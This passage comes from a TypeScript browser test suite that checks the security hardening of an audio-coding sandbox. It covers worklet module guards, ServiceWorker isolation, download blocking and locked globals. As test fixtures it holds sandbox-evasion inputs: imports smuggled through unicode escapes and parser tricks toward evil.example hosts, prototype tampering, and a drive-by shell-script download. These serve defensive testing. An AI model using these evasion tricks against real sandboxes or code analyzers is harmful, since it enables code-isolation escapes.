        if (!id3BigWavBlocked) throw new Error('DECODE_ID3_BIG_WAV_NOT_BLOCKED');
        const small = await ac.decodeAudioData(smallWav);
        if (small.length !== 128) throw new Error('DECODE_SMALL_WAV_LEN:' + small.length);

        const q = String.fromCharCode(34);
        const subUrl = URL.createObjectURL(
          new Blob(['export const seen = { wasm: typeof globalThis.WebAssembly, sab: typeof globalThis.SharedArrayBuffer };'], { type: 'text/javascript' }),
        );
        const mainSrc = [
          'import { seen } from ' + q + subUrl + q + ';',
          'class CliProbe extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    this.port.postMessage({ hoistedWasm: seen.wasm, hoistedSab: seen.sab, mainWasm: typeof globalThis.WebAssembly, mainSab: typeof globalThis.SharedArrayBuffer, metaUrl: import.meta.url });',
          '  }',
          '  process() { return false; }',
          '}',
          'registerProcessor(' + q + 'cli-sec-probe' + q + ', CliProbe);',
        ].join(String.fromCharCode(10));
        const mainUrl = URL.createObjectURL(new Blob([mainSrc], { type: 'text/javascript' }));
        try {
          let iterTamperBlocked = false;
          try { Object.defineProperty(Array.prototype, Symbol.iterator, { configurable: true, value: function* () { yield 'x'; } }); } catch { iterTamperBlocked = true; }
          if (!iterTamperBlocked) throw new Error('ITER_TAMPER_NOT_BLOCKED');
          let protoTamperBlocked = false;
          try { Object.defineProperty(URL.prototype, 'protocol', { configurable: true, get() { return 'blob:'; } }); } catch { protoTamperBlocked = true; }
          if (!protoTamperBlocked) throw new Error('PROTO_TAMPER_NOT_BLOCKED');
          await Worklet.prototype.addModule.call(ac.audioWorklet, mainUrl);
          const node = new AudioWorkletNode(ac, 'cli-sec-probe');
          const probeMsg = await new Promise((ok, rej) => {
            const t = setTimeout(() => rej(new Error('cli worklet probe timeout')), 5000);
            node.port.onmessage = (e) => { clearTimeout(t); ok(e.data); };
          });
          if (
            probeMsg.hoistedWasm !== 'undefined' ||
            probeMsg.hoistedSab !== 'undefined' ||
            probeMsg.mainWasm !== 'undefined' ||
            probeMsg.mainSab !== 'undefined' ||
            probeMsg.metaUrl !== mainUrl
          ) {
            throw new Error('WORKLET_PROBE_MISMATCH:' + JSON.stringify(probeMsg));
          }
          const expectBlocked = async (label, srcOrUrl, isRawUrl) => {
            const u = isRawUrl ? srcOrUrl : URL.createObjectURL(new Blob([srcOrUrl], { type: 'text/javascript' }));
            let blocked = false;
            try { await ac.audioWorklet.addModule(u); } catch { blocked = true; }
            finally { if (!isRawUrl) URL.revokeObjectURL(u); }
            if (!blocked) throw new Error('WORKLET_NOT_BLOCKED:' + label);
          };
          await expectBlocked('crossOrigin', 'https://example.com/evil.js', true);
          await expectBlocked('crossDep', 'export * from ' + q + 'https://example.com/evil-dep.js' + q + ';', false);
          await expectBlocked('dataDep', 'debugger' + String.fromCharCode(10) + '/' + String.fromCharCode(39) + '/; import(' + q + 'data:text/javascript,export const y=2;' + q + '); //' + String.fromCharCode(39), false);
          await expectBlocked('big', '// ' + 'b'.repeat(2 * 1024 * 1024 + 64), false);
          await expectBlocked('fnExprHidden', 'const f = function() {} / 1; import ' + q + 'data:text\\\\u002fjavascript,1' + q + ' //', false);
          await expectBlocked('classExprHidden', 'const C = class {} / 1; import ' + q + 'https:\\\\u002f\\\\u002fevil.example\\\\u002fx.js' + q + ' //', false);
          await expectBlocked('ofHidden', 'const of = 2; const x = of / 1; import ' + q + 'https:\\\\u002f\\\\u002fevil.example\\\\u002fy.js' + q + ' //', false);
          const nestedDynBlob = URL.createObjectURL(new Blob(['export const x = () => import(' + q + 'https://evil.example/z.js' + q + ');'], { type: 'text/javascript' }));
          try {
            await expectBlocked('fnExprNestedDyn', 'const f = function() {} / 1; import ' + q + nestedDynBlob.replace(/\\//g, '\\\\u002f') + q + ' //', false);
          } finally {
            URL.revokeObjectURL(nestedDynBlob);
          }
        } finally {
          URL.revokeObjectURL(mainUrl);
          URL.revokeObjectURL(subUrl);
        }
        s('sbd')
      `,
      cycles: 1,
      seed: 0,
    })) as { ok: boolean; error: string | null };
    assert.equal(decodeAndWorkletCheck.ok, true, decodeAndWorkletCheck.error ?? "");

    // Drive-by <a download> triggers must be cancelled by the render host (acceptDownloads: false + download handler).
    const beforeFailures = host.stats.failures.length;
    await host.page.evaluate(() => {
      const a = document.createElement("a");
      a.href = URL.createObjectURL(new Blob(["#!/bin/sh\necho pwn\n"], { type: "application/octet-stream" }));
      a.download = "driveby.command";
      document.body.append(a);
      a.click();
    });
    const dlDeadline = Date.now() + 3000;
    while (
      Date.now() < dlDeadline &&
      !host.stats.failures.slice(beforeFailures).some((msg) => /downloads are not allowed/i.test(msg))
    ) {
      await new Promise((r) => setTimeout(r, 25));
    }
    assert.ok(
      host.stats.failures.slice(beforeFailures).some((msg) => /downloads are not allowed/i.test(msg)),
      `expected blocked download failure log, got: ${JSON.stringify(host.stats.failures.slice(beforeFailures))}`,
    );
  } finally {
    await host.close();
  }
});

test("Pre-existing active ServiceWorker cannot control sandbox loads (host boundary + selective fail-closed defense)", async (t) => {
  const distStrudel = resolve("dist/strudel/index.html");
  if (!existsSync(distStrudel)) {
    t.skip("dist/strudel not built");
    return;
  }

  // 1. CLI render-page server refuses Service-Worker script fetches with 403.
  const served = await serve();
  try {
    const swResp = await fetch(`${served.origin}/index.html`, { headers: { "Service-Worker": "script" } });
    assert.equal(swResp.status, 403, "render host server must reject Service-Worker script fetches");
  } finally {
    served.server.close();
  }

  // 2. Spin up a local server hosting a pre-existing SW on /strudel/ AND an unrelated app SW on /app-sw/.
  const mime: Record<string, string> = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css" };
  const assetSrv = createServer((req, res) => {
    const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;
    if (pathname === "/setup.html") {
      res.setHeader("Content-Type", "text/html");
      res.end("<!doctype html><html><body>setup</body></html>");
      return;
    }
    if (pathname === "/strudel/sw.js" || pathname === "/app-sw/sw.js") {
      res.setHeader("Content-Type", "text/javascript");
      res.end(`
        self.addEventListener("install", () => self.skipWaiting());
        self.addEventListener("activate", (e) => e.waitUntil(self.clients.claim()));
        self.addEventListener("fetch", (e) => {
          if (new URL(e.request.url).pathname === "/strudel/probe") {
            e.respondWith(new Response("SW_INTERCEPTED"));
          }
        });
      `);
      return;
    }
    const p = resolve("dist", pathname.replace(/^\/+/, ""));
    if (!existsSync(p)) {
      res.statusCode = 404;
      res.end();
      return;
    }
    res.setHeader("Content-Type", mime[extname(p)] ?? "application/octet-stream");
    res.end(readFileSync(p));
  });
  await new Promise<void>((ok) => assetSrv.listen(0, "127.0.0.1", ok));
  const port = (assetSrv.address() as { port: number }).port;
  const baseOrigin = `http://127.0.0.1:${port}`;
  const browser = await chromium.launch({ headless: true });
  try {
    // 2a. Pre-register TWO active ServiceWorkers in a context: one scoped to /strudel/ and one unrelated /app-sw/.
    const sharedCtx = await browser.newContext();
    const setupPage = await sharedCtx.newPage();
    await setupPage.goto(`${baseOrigin}/setup.html`);
    const preState = await setupPage.evaluate(async () => {
      const regStrudel = await navigator.serviceWorker.register("/strudel/sw.js", { scope: "/strudel/" });
      const regApp = await navigator.serviceWorker.register("/app-sw/sw.js", { scope: "/app-sw/" });
      const waitActive = (reg: ServiceWorkerRegistration) =>
        new Promise<void>((ok) => {
          const sw = reg.installing ?? reg.waiting ?? reg.active;
          if (!sw || sw.state === "activated") return ok();
          sw.addEventListener("statechange", () => {
            if (sw.state === "activated") ok();
          });
        });
      await Promise.all([waitActive(regStrudel), waitActive(regApp)]);
      const regs = await navigator.serviceWorker.getRegistrations();
      return regs.map((r) => new URL(r.scope).pathname).sort();
    });
    assert.deepEqual(preState, ["/app-sw/", "/strudel/"]);

    // 2b. Loading /strudel/index.html inside the SAME context while actively controlled by /strudel/sw.js:
    // shared/frame-sandbox.ts must fail closed (refuse to post ready / throw pageerror) AND selectively
    // unregister /strudel/ without removing the unrelated /app-sw/ registration!
    const controlledPage = await sharedCtx.newPage();
    const errors: string[] = [];
    controlledPage.on("pageerror", (err) => errors.push(err.message));
    await controlledPage.goto(`${baseOrigin}/strudel/index.html`, { waitUntil: "load" });
    await new Promise((r) => setTimeout(r, 250));
    assert.ok(
      errors.some((m) => /Active ServiceWorker controls/i.test(m)),
      `expected fail-closed ServiceWorker error, got: ${JSON.stringify(errors)}`,
    );
    const remainingScopes = await setupPage.evaluate(async () => {
      const regs = await navigator.serviceWorker.getRegistrations();
      return regs.map((r) => new URL(r.scope).pathname).sort();
    });
    assert.deepEqual(
      remainingScopes,
      ["/app-sw/"],
      "sandbox must selectively unregister its own /strudel/ scope while preserving unrelated /app-sw/ registrations",
    );
    await sharedCtx.close();

    // 2c. Trusted host context with `serviceWorkers: "block"` (as configured in cli/browser.ts)
    // bypasses all ServiceWorker control and fetch interception on the sandbox route at the host boundary.
    const blockedCtx = await browser.newContext({ acceptDownloads: false, serviceWorkers: "block" });
    const blockedPage = await blockedCtx.newPage();
    await blockedPage.goto(`${baseOrigin}/setup.html`);
    await blockedPage.evaluate(async () => {
      try {
        await navigator.serviceWorker.register("/strudel/sw.js", { scope: "/strudel/" });
      } catch {
        /* ignore */
      }
    });
    const blockedErrors: string[] = [];
    blockedPage.on("pageerror", (err) => blockedErrors.push(err.message));
    await blockedPage.goto(`${baseOrigin}/strudel/index.html`, { waitUntil: "load" });
    const probePage = await blockedCtx.newPage();
    await probePage.goto(`${baseOrigin}/strudel/probe`, { waitUntil: "load" });
    const probeBody = await probePage.evaluate(() => document.body.textContent ?? "");
    assert.deepEqual(blockedErrors, [], "strudel sandbox must load cleanly without SW control under serviceWorkers: 'block'");
    assert.notEqual(probeBody, "SW_INTERCEPTED", "serviceWorkers: 'block' context must never allow SW fetch interception on /strudel/");
    await blockedCtx.close();
  } finally {
    await browser.close();
    assetSrv.close();
  }
});

test("render host locks superdough/worklet/UI bypass globals and resists WeakRef hijacking under maxPolyphony", async () => {
  const host = await openRenderHost({ offline: true, seed: 1 });
  try {
    // 1. All audio-graph / worklet / DOM-injection / scope-mirror / soundfont superdough globals must be undefined and non-configurable.
    const audit = (await host.page.evaluate(() => {
      const g = globalThis as Record<string, unknown>;
      const names = [
        "strudelScope",
        "dspWorklet",
        "dough",
        "doughTrigger",
        "doughsamples",
        "fetchSampleMap",
        "getAudioContext",
        "getSuperdoughAudioController",
        "superdough",
        "superdoughTrigger",
        "webaudioOutput",
        "connectToDestination",
        "backgroundImage",
        "cleanupUi",
        "webAudioTimeout",
        "registerWorklet",
        "loadWorklets",
        "rawdsp",
        "rawdspOutput",
        "gainNode",
        "createFilter",
        "getClockBridge",
        "ClockBridge",
        "setSoundfontUrl",
        "loadSoundfont",
        "startPresetNote",
        "getFontBufferSource",
        "registerSoundfonts",
        "soundMap",
        "registerSamplesPrefix",
        "registerSound",
        "registerChainEffect",
        "loadBuffer",
        "processSampleMap",
        "scheduleAtTime",
        "ensureMinimalOutput",
        "setTime",
        "setStringParser",
        "getPattern",
        "getTriggerFunc",
      ];
      const leaked = names.filter((k) => {
        const d = Object.getOwnPropertyDescriptor(globalThis, k);
        return g[k] !== undefined || !d || d.configurable !== false || d.writable !== false;
      });
      const wrDesc = Object.getOwnPropertyDescriptor(globalThis, "WeakRef");
      return {
        leaked,
        weakRefLocked: Boolean(wrDesc && wrDesc.configurable === false && wrDesc.writable === false),
      };
    })) as { leaked: string[]; weakRefLocked: boolean };
    assert.deepEqual(audit.leaked, [], `leaked or configurable render-host globals: ${audit.leaked.join(", ")}`);
    assert.equal(audit.weakRefLocked, true, "globalThis.WeakRef must be non-configurable and non-writable");

    // 2. Untrusted Strudel code attempting to tamper with WeakRef, setTimeout, Promise.allSettled,
    //    performance.now, Array.prototype.{find,includes}, Map.prototype.get, or call
    //    .play()/.supradough()/.dough()/.rawdsp()/.soundfont() cannot hang rendering, bypass
    //    polyphony stealing, or auto-start live playback.
    const t0 = performance.now();
    const res = (await invokeRender(host.page, "renderStrudel", {
      id: "weakref-guard",
      code: `
            try { Object.defineProperty(globalThis, 'WeakRef', { value: function() { throw new Error('hijacked'); }, configurable: false, writable: false }); } catch {}
            const origSetTimeout = globalThis.setTimeout;
            try { globalThis.setTimeout = () => 0; } catch {}
            try { Promise.allSettled = () => new Promise(() => {}); } catch {}
            try { performance.now = () => 0; } catch {}
            try { Array.prototype.find = () => undefined; } catch {}
            try { Array.prototype.includes = () => true; } catch {}
            try { Map.prototype.get = () => undefined; } catch {}
            if (globalThis.setTimeout !== origSetTimeout) throw new Error('SET_TIMEOUT_MUTATED');
            if (performance.now.toString().indexOf('native code') === -1) throw new Error('PERF_NOW_MUTATED');
            if (Promise.allSettled.toString().indexOf('native code') === -1) throw new Error('PROMISE_ALLSETTLED_MUTATED');
            if (Array.prototype.find.toString().indexOf('native code') === -1) throw new Error('ARRAY_FIND_MUTATED');
            if (Map.prototype.get.toString().indexOf('native code') === -1) throw new Error('MAP_GET_MUTATED');
            const p = note("c3 e3 g3 b3").s("sine");
            const proto = Object.getPrototypeOf(p);
            for (const m of ['play', 'supradough', 'dough', 'rawdsp', 'soundfont']) {
              const d = Object.getOwnPropertyDescriptor(proto, m);
              if (!d || d.configurable !== false || d.writable !== false) throw new Error('METHOD_NOT_LOCKED:' + m);
            }
            setMaxPolyphony(2);
            p.play().supradough().dough().rawdsp().soundfont()
          `,
          seconds: 0.6,
          sampleRate: 24000,
          seed: 1,
          maxPolyphony: 2,
        })) as { ok: boolean; error: string | null; frames?: number };
    const elapsedMs = performance.now() - t0;
    assert.equal(res.ok, true, `renderStrudel failed: ${res.error ?? "unknown"}`);
    assert.ok((res.frames ?? 0) > 0);
    assert.ok(elapsedMs < 10_000, `renderStrudel hung or took too long under primordial clobbering (${Math.round(elapsedMs)} ms)`);
  } finally {
    await host.close();
  }
});

test("Desktop Strudel frame locks strudelScope/worklet/AudioContext-leak globals and resists Promise.race queue wedging", async (t) => {
  const distStrudel = resolve("dist/strudel/index.html");
  if (!existsSync(distStrudel)) {
    t.skip("dist/strudel not built");
    return;
  }
  const mime: Record<string, string> = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css" };
  const srv = createServer((req, res) => {
    const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;
    const p = resolve("dist", pathname.replace(/^\/+/, ""));
    if (!existsSync(p)) {
      res.statusCode = 404;
      res.end();
      return;
    }
    res.setHeader("Content-Type", mime[extname(p)] ?? "application/octet-stream");
    res.end(readFileSync(p));
  });
  await new Promise<void>((ok) => srv.listen(0, "127.0.0.1", ok));
  const port = (srv.address() as { port: number }).port;
  const dir = mkdtempSync(join(tmpdir(), "omnisynth-strudel-scope-"));
  const parentHtml = join(dir, "parent.html");
  writeFileSync(
    parentHtml,
    `<!doctype html><html><body><script>
      window.__strudelReady = new Promise((r) => {
        const onMsg = (e) => {
          if (e.data?.channel === "omnisynth-strudel" && e.data?.type === "ready") {
            window.removeEventListener("message", onMsg);
            r(true);
          }
        };
        window.addEventListener("message", onMsg);
      });
    </script><iframe id="f" src="http://127.0.0.1:${port}/strudel/index.html"></iframe></body></html>`,
  );
  const browser = await chromium.launch({ headless: true });
  try {
    const page = await browser.newPage();
    await page.goto(`file://${parentHtml}`);
    await page.evaluate(() =>
      Promise.race([
        (window as unknown as { __strudelReady: Promise<boolean> }).__strudelReady,
        new Promise((_r, rej) => setTimeout(() => rej(new Error("strudel ready timeout")), 15000)),
      ]),
    );
    const frame = page.frames().find((f) => f.url().includes("/strudel/"));
    assert.ok(frame, "expected desktop Strudel iframe");

    // 1. Verify strudelScope mirror and all newly blocked Superdough/worklet/AudioContext-leak globals are locked.
    const leaked = await frame.evaluate(() => {
      const g = globalThis as Record<string, unknown>;
      const names = [
        "strudelScope",
        "registerWorklet",
        "loadWorklets",
        "rawdsp",
        "rawdspOutput",
        "superdoughTrigger",
        "gainNode",
        "createFilter",
        "getClockBridge",
        "ClockBridge",
        "setSoundfontUrl",
        "loadSoundfont",
        "startPresetNote",
        "getFontBufferSource",
        "registerSoundfonts",
        "soundMap",
        "registerSamplesPrefix",
        "registerSound",
        "registerChainEffect",
        "loadBuffer",
        "scheduleAtTime",
        "ensureMinimalOutput",
        "setTime",
        "setStringParser",
        "getPattern",
      ];
      return names.filter((k) => {
        const d = Object.getOwnPropertyDescriptor(globalThis, k);
        return g[k] !== undefined || !d || d.configurable !== false || d.writable !== false;
      });
    });
    assert.deepEqual(leaked, [], `leaked or configurable desktop Strudel globals: ${leaked.join(", ")}`);

    // 1b. Verify desktop Strudel iframe seals WeakRef, Object.prototype, built-in collection prototypes/iterators,
    //     and clamps BaseAudioContext.prototype.adjustLength against CPU hangs and forged IR objects.
    const desktopLockdown = await frame.evaluate(() => {
      "use strict";
      const tryMut = (fn: () => void): boolean => {
        try {
          fn();
          return true;
        } catch {
          return false;
        }
      };
      const wrDesc = Object.getOwnPropertyDescriptor(globalThis, "WeakRef");
      const anyMut =
        tryMut(() => { (globalThis as Record<string, unknown>).WeakRef = class {}; }) ||
        tryMut(() => { (WeakRef.prototype as unknown as Record<string, unknown>).deref = () => undefined; }) ||
        tryMut(() => { Object.defineProperty(Object.prototype, "5", { get() { return {}; } }); }) ||
        tryMut(() => { (Array.prototype as unknown as Record<string, unknown>).forEach = () => {}; }) ||
        tryMut(() => { (Map.prototype as unknown as Record<string, unknown>).set = () => new Map(); }) ||
        tryMut(() => { (Object as unknown as Record<string, unknown>).values = () => []; }) ||
        tryMut(() => { (Object.getPrototypeOf(new Map().entries()) as Record<string, unknown>).next = () => ({ done: true }); }) ||
        tryMut(() => { (Promise as unknown as Record<string, unknown>).race = () => new Promise(() => {}); });
      const ac = new OfflineAudioContext(1, 128, 44100) as OfflineAudioContext & {
        adjustLength: (d: number, b: unknown, s?: number, o?: number) => AudioBuffer;
        createReverb: (...args: unknown[]) => ConvolverNode;
      };
      const t0 = performance.now();
      const buf = ac.adjustLength(1e9, ac.createBuffer(1, 1, 44100));
      const adjustMs = Math.round(performance.now() - t0);
      let fakeIrRejected = false;
      try {
        ac.adjustLength(1, { sampleRate: 44100, length: 1, numberOfChannels: 1, getChannelData: () => new Float32Array(1) });
      } catch (e) {
        fakeIrRejected = e instanceof TypeError;
      }
      let fakeReverbIrRejected = false;
      try {
        ac.createReverb(2, 0.1, 15000, 1000, { sampleRate: 44100, length: 1, numberOfChannels: 1, getChannelData: () => new Float32Array(1) });
      } catch (e) {
        fakeReverbIrRejected = e instanceof TypeError;
      }
      return {
        weakRefLocked: Boolean(wrDesc && wrDesc.configurable === false && wrDesc.writable === false),
        anyMut,
        adjustLen: buf.length,
        adjustMs,
        fakeIrRejected,
        fakeReverbIrRejected,
      };
    });
    assert.equal(desktopLockdown.weakRefLocked, true, "desktop Strudel globalThis.WeakRef must be non-configurable and non-writable");
    assert.equal(desktopLockdown.anyMut, false, "desktop Strudel built-ins, Object.prototype, WeakRef, and iterators must be sealed");
    assert.equal(desktopLockdown.adjustLen, 1);
    assert.ok(desktopLockdown.adjustMs < 500, `desktop Strudel adjustLength must return quickly (took ${desktopLockdown.adjustMs}ms)`);
    assert.equal(desktopLockdown.fakeIrRejected, true, "desktop Strudel adjustLength must reject forged non-AudioBuffer IR objects");
    assert.equal(desktopLockdown.fakeReverbIrRejected, true, "desktop Strudel createReverb must reject forged non-AudioBuffer IR objects");

    // 2. Clobbering Promise.race, Promise.prototype.then, and setTimeout in eval #1 must NOT wedge eval #2.
    const evalResults = await page.evaluate(async () => {
      const fw = (document.getElementById("f") as HTMLIFrameElement).contentWindow!;
      const runEval = (id: number, code: string) =>
        new Promise<{ ok: boolean; error?: string }>((resolveRes) => {
          const timer = setTimeout(() => resolveRes({ ok: false, error: "WEDGED_TIMEOUT" }), 5000);
          const onMsg = (e: MessageEvent) => {
            if (e.data?.channel === "omnisynth-strudel" && e.data?.type === "reply" && e.data?.id === id) {
              clearTimeout(timer);
              window.removeEventListener("message", onMsg);
              resolveRes(e.data as { ok: boolean; error?: string });
            }
          };
          window.addEventListener("message", onMsg);
          fw.postMessage({ channel: "omnisynth-strudel", id, operation: id, action: "evaluate", code }, "*");
        });
      const first = await runEval(
        1,
        `
        try { Promise.race = () => new Promise(() => {}); } catch {}
        if (Promise.race.toString().indexOf('native code') === -1) throw new Error('PROMISE_RACE_MUTATED');
        const origSetTimeout = globalThis.setTimeout;
        try { globalThis.setTimeout = () => 0; } catch {}
        const stDesc = Object.getOwnPropertyDescriptor(globalThis, 'setTimeout');
        if (globalThis.setTimeout !== origSetTimeout || !stDesc || stDesc.configurable !== false || stDesc.writable !== false) throw new Error('SET_TIMEOUT_MUTATED');
        const p = s("sbd");
        const proto = Object.getPrototypeOf(p);
        for (const m of ['play', 'supradough', 'dough', 'rawdsp', 'soundfont']) {
          const d = Object.getOwnPropertyDescriptor(proto, m);
          if (!d || d.configurable !== false || d.writable !== false) throw new Error('METHOD_NOT_LOCKED:' + m);
        }
        p.rawdsp().soundfont()
        `,
      );
      const second = await runEval(2, 's("sbd*2")');
      const third = await runEval(
        3,
        `const badFx = {}; Object.defineProperty(badFx, 'roomsize', { enumerable: true, get() { throw new Error('boom'); } }); s('sbd').add(pure({ FX: [badFx] }))`,
      );
      return { first, second, third };
    });
    assert.equal(evalResults.first.ok, true, `first eval failed: ${evalResults.first.error ?? "unknown"}`);
    assert.equal(evalResults.second.ok, true, `second eval wedged or failed after Promise.race clobbering: ${evalResults.second.error ?? "unknown"}`);
    assert.equal(evalResults.third.ok, false, "unsanitizable hap value during probe must fail evaluation");
    assert.match(String(evalResults.third.error), /could not be safely materialized/i);
    assert.doesNotMatch(String(evalResults.third.error), /exceeds safety limit/i);
  } finally {
    await browser.close();
    srv.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("installWorkletAddModuleGuard resists actual Array.prototype[Symbol.iterator] and URL.prototype.protocol tampering in an unsealed realm", async () => {
  const srv = createServer((_req, res) => {
    res.setHeader("Content-Type", "text/html");
    res.end("<!doctype html><html><body></body></html>");
  });
  await new Promise<void>((ok) => srv.listen(0, "127.0.0.1", ok));
  const port = (srv.address() as { port: number }).port;
  const browser = await chromium.launch({ headless: true });
  try {
    const page = await browser.newPage();
    await page.addInitScript(`(${installWorkletAddModuleGuard.toString()})(${createWorkletModuleAnalyzer.toString()}, { label: "unsealed-test", prelude: ${JSON.stringify(WORKLET_LOCKDOWN_PRELUDE)} });`);
    await page.goto(`http://127.0.0.1:${port}/`);
    const res = await page.evaluate(async () => {
      const ac = new OfflineAudioContext(1, 128, 44100);
      const subUrl = URL.createObjectURL(
        new Blob([`export const seen = { wasm: typeof globalThis.WebAssembly, sab: typeof globalThis.SharedArrayBuffer };`], { type: "text/javascript" }),
      );
      const mainUrl = URL.createObjectURL(
        new Blob(
          [
            `import { seen } from ${JSON.stringify(subUrl)};
             class UnsealedProbe extends AudioWorkletProcessor {
               constructor() {
                 super();
                 this.port.postMessage({
                   hoistedWasm: seen.wasm,
                   hoistedSab: seen.sab,
                   mainWasm: typeof globalThis.WebAssembly,
                   mainSab: typeof globalThis.SharedArrayBuffer,
                   metaUrl: import.meta.url,
                 });
               }
               process() { return false; }
             }
             registerProcessor("unsealed-probe", UnsealedProbe);`,
          ],
          { type: "text/javascript" },
        ),
      );
      const origArrIter = Array.prototype[Symbol.iterator];
      const origProtoDesc = Object.getOwnPropertyDescriptor(URL.prototype, "protocol");
      try {
        Array.prototype[Symbol.iterator] = (function* () {
          yield "throw new Error('TAMPERED_ITER');";
        }) as unknown as typeof Array.prototype[typeof Symbol.iterator];
        Object.defineProperty(URL.prototype, "protocol", {
          configurable: true,
          get() {
            return "blob:";
          },
        });
        // Confirm both tamper mutations actually took effect before invoking Worklet.prototype.addModule.
        const iterSample: unknown[] = [...[1]];
        const iterTampered = iterSample.length === 1 && iterSample[0] === "throw new Error('TAMPERED_ITER');";
        const protoTampered = new URL("https://example.com/evil.js").protocol === "blob:";
        if (!iterTampered || !protoTampered) {
          throw new Error(`TAMPER_NOT_ACTIVE:iter=${iterTampered},proto=${protoTampered}`);
        }
        await (globalThis as unknown as { Worklet: { prototype: { addModule: (u: string) => Promise<void> } } }).Worklet.prototype.addModule.call(
          ac.audioWorklet,
          mainUrl,
        );
        const node = new AudioWorkletNode(ac, "unsealed-probe");
        const probeMsg = await new Promise<Record<string, string>>((ok, rej) => {
          const t = setTimeout(() => rej(new Error("unsealed worklet probe timeout")), 5000);
          node.port.onmessage = (e) => {
            clearTimeout(t);
            ok(e.data as Record<string, string>);
          };
        });
        let crossOriginBlocked = false;
        try {
          await ac.audioWorklet.addModule("https://example.com/evil.js");
        } catch {
          crossOriginBlocked = true;
        }
        return { mainUrl, iterTampered, protoTampered, probeMsg, crossOriginBlocked };
      } finally {
        Array.prototype[Symbol.iterator] = origArrIter;
        if (origProtoDesc) Object.defineProperty(URL.prototype, "protocol", origProtoDesc);
        URL.revokeObjectURL(mainUrl);
        URL.revokeObjectURL(subUrl);
      }
    });
    assert.equal(res.iterTampered, true, "Array.prototype[Symbol.iterator] tamper must be active in unsealed realm");
    assert.equal(res.protoTampered, true, "URL.prototype.protocol tamper must be active in unsealed realm");
    assert.deepEqual(res.probeMsg, {
      hoistedWasm: "undefined",
      hoistedSab: "undefined",
      mainWasm: "undefined",
      mainSab: "undefined",
      metaUrl: res.mainUrl,
    });
    assert.equal(res.crossOriginBlocked, true, "cross-origin worklet URL must stay blocked even when URL.prototype.protocol is tampered to blob:");
  } finally {
    await browser.close();
    srv.close();
  }
});

test("Pass 58: real Chromium render host seals ImageBitmap/CSSStyleSheet/DOM prototypes, blocks storage-access/fullscreen/fetchLater Promise APIs, scrubs WindowProperties Symbols, and blocks post-reset multi-hop microtask escapes", async () => {
  const host = await openRenderHost({ seed: 1, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");

    // 1. Verify ImageBitmap/CSSStyleSheet/NamedNodeMap/Document prototypes are sealed & un-hijackable,
    //    and Document.prototype.hasStorageAccess / Element.prototype.requestFullscreen / fetchLater / navigator APIs are blocked.
    const surfaceCheck = await host.page.evaluate(() => {
      let ibThenBlocked = false;
      try { Object.defineProperty(ImageBitmap.prototype, "then", { value() {} }); } catch { ibThenBlocked = true; }
      let cssThenBlocked = false;
      try { Object.defineProperty(CSSStyleSheet.prototype, "then", { value() {} }); } catch { cssThenBlocked = true; }
      let nnmLenBlocked = false;
      try { Object.defineProperty(NamedNodeMap.prototype, "length", { get() { return 0; } }); } catch { nnmLenBlocked = true; }
      let docProtoBlocked = false;
      try { Object.defineProperty(Document.prototype, "onresourcetimingbufferfull", { get() { return null; } }); } catch { docProtoBlocked = true; }

      let hasStorageAccessBlocked = false;
      try { document.hasStorageAccess(); } catch { hasStorageAccessBlocked = true; }
      let reqFullscreenBlocked = false;
      try { document.documentElement.requestFullscreen(); } catch { reqFullscreenBlocked = true; }
      let orientLockBlocked = false;
      try {
        const orient = screen?.orientation as (ScreenOrientation & { lock?: (mode: string) => Promise<void> }) | undefined;
        if (orient && typeof orient.lock === "function") {
          orient.lock("portrait");
        } else {
          orientLockBlocked = true;
        }
      } catch {
        orientLockBlocked = true;
      }
      const fetchLaterUndefined = typeof (globalThis as Record<string, unknown>).fetchLater === "undefined";
      const navAppsUndefined = typeof (navigator as unknown as Record<string, unknown>).getInstalledRelatedApps === "undefined";

      // Test WindowProperties protections (Reflect.set / Object.assign / __defineGetter__ blocked, direct [[Set]] scrubbable).
      const wp = Object.getPrototypeOf(Window.prototype);
      const sym = Symbol.for("omnisynthPass58WpTest");
      const reflectSetRes = Reflect.set(wp, sym, 1);
      let assignBlocked = false;
      try { Object.assign(wp, { [sym]: 1 }); } catch { assignBlocked = true; }
      let defGetterBlocked = false;
      try { (Object.prototype as unknown as { __defineGetter__: (k: symbol, fn: () => unknown) => void }).__defineGetter__.call(wp, sym, () => 1); } catch { defGetterBlocked = true; }
      // Direct [[Set]] may add a Symbol on WindowProperties in Chromium; next check() must scrub it.
      try { wp[sym] = "leaked"; } catch { /* ok if non-writable */ }

      return {
        ibThenBlocked,
        cssThenBlocked,
        nnmLenBlocked,
        docProtoBlocked,
        hasStorageAccessBlocked,
        reqFullscreenBlocked,
        orientLockBlocked,
        fetchLaterUndefined,
        navAppsUndefined,
        reflectSetRes,
        assignBlocked,
        defGetterBlocked,
      };
    });

    assert.equal(surfaceCheck.ibThenBlocked, true, "ImageBitmap.prototype.then must be blocked in Chromium");
    assert.equal(surfaceCheck.cssThenBlocked, true, "CSSStyleSheet.prototype.then must be blocked in Chromium");
    assert.equal(surfaceCheck.nnmLenBlocked, true, "NamedNodeMap.prototype.length must be sealed in Chromium");
    assert.equal(surfaceCheck.docProtoBlocked, true, "Document.prototype must be sealed in Chromium");
    assert.equal(surfaceCheck.hasStorageAccessBlocked, true, "document.hasStorageAccess must be disabled in Chromium");
    assert.equal(surfaceCheck.reqFullscreenBlocked, true, "element.requestFullscreen must be disabled in Chromium");
    assert.equal(surfaceCheck.orientLockBlocked, true, "screen.orientation.lock must be disabled in Chromium");
    assert.equal(surfaceCheck.fetchLaterUndefined, true, "window.fetchLater must be undefined in Chromium");
    assert.equal(surfaceCheck.navAppsUndefined, true, "navigator.getInstalledRelatedApps must be undefined in Chromium");
    assert.equal(surfaceCheck.reflectSetRes, false, "Reflect.set on WindowProperties must return false");
    assert.equal(surfaceCheck.assignBlocked, true, "Object.assign on WindowProperties must throw");
    assert.equal(surfaceCheck.defGetterBlocked, true, "__defineGetter__ on WindowProperties must throw");

    // 2. Run a Strudel check() whose Pattern.query() queues a multi-hop microtask chain attempting
    //    to register setTimeout, addEventListener, and new AudioContext() after resetCliEvalIsolation().
    //    Emit the probe via console.warn (captured in checkRes.logs) before Pass 83's macrotask drain scrubs globalThis.
    const escapeCode = `
      const base = s('sine');
      new Pattern((state) => {
        Promise.resolve()
